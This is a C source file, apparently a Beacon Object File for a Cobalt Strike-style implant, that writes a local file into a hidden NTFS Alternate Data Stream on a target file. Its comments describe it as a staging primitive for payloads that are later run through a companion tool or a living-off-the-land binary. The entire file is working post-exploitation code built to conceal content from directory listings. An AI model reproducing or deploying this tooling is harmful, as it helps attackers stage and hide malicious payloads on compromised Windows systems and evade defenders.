/*
 * bof-ads-write <target-file> <stream-name> <source-file>
 *
 * Write a local file into an NTFS Alternate Data Stream.  The base file must
 * exist (or is created empty first) so the stream has an owner.  ADS content
 * is not visible in a normal directory listing and is preserved by some copy
 * operations.
 *
 * This is a staging primitive, not an execution primitive; use bof-ads-exec
 * or a LOLBIN to run the content.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

void go(char *args, int alen)
{
    datap parser;
    char *target, *stream, *source;
    int tlen = 0, slen = 0, srclen = 0;
    char ads[1200];
    unsigned char *data = NULL;
    unsigned int size = 0;
    HANDLE h;
    DWORD wrote = 0;

    BeaconDataParse(&parser, args, alen);
    target = BeaconDataExtract(&parser, &tlen);
    stream = BeaconDataExtract(&parser, &slen);
    source = BeaconDataExtract(&parser, &srclen);
    if (!target || !target[0] || !stream || !stream[0] ||
        !source || !source[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: ads-write <target-file> <stream-name> <source-file>\n");
        return;
    }

    if (bof_strchr(stream, ':') || bof_strchr(stream, '\\')) {
        bof_error_text("stream", "stream name must not contain ':' or '\\'");
        return;
    }

    if (bof_read_file(source, &data, &size) != 0) {
        bof_error_text("source", "cannot read the source file");
        bof_error_context("path", source);
        return;
    }

    /* Make sure the base file exists. */
    h = KERNEL32$CreateFileA(target, GENERIC_WRITE, 0, NULL, OPEN_ALWAYS,
                             FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        bof_error_win32("CreateFile(base)", KERNEL32$GetLastError(),
                        "cannot create/open the base file");
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }
    KERNEL32$CloseHandle(h);

    bof_strncpy(ads, target, sizeof(ads));
    bof_strncat(ads, ":", sizeof(ads) - bof_strlen(ads) - 1);
    bof_strncat(ads, stream, sizeof(ads) - bof_strlen(ads) - 1);

    h = KERNEL32$CreateFileA(ads, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                             FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        bof_error_win32("CreateFile(stream)", KERNEL32$GetLastError(),
                        "cannot create the alternate data stream");
        bof_error_context("ads", ads);
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }

    if (KERNEL32$WriteFile(h, data, size, &wrote, NULL) && wrote == size) {
        KERNEL32$FlushFileBuffers(h);
        BeaconPrintf(CALLBACK_OUTPUT, "[+] wrote %u byte(s) to %s\n",
                     size, ads);
    } else {
        bof_error_win32("WriteFile(stream)", KERNEL32$GetLastError(),
                        "the stream write failed");
    }
    KERNEL32$CloseHandle(h);
    KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
}
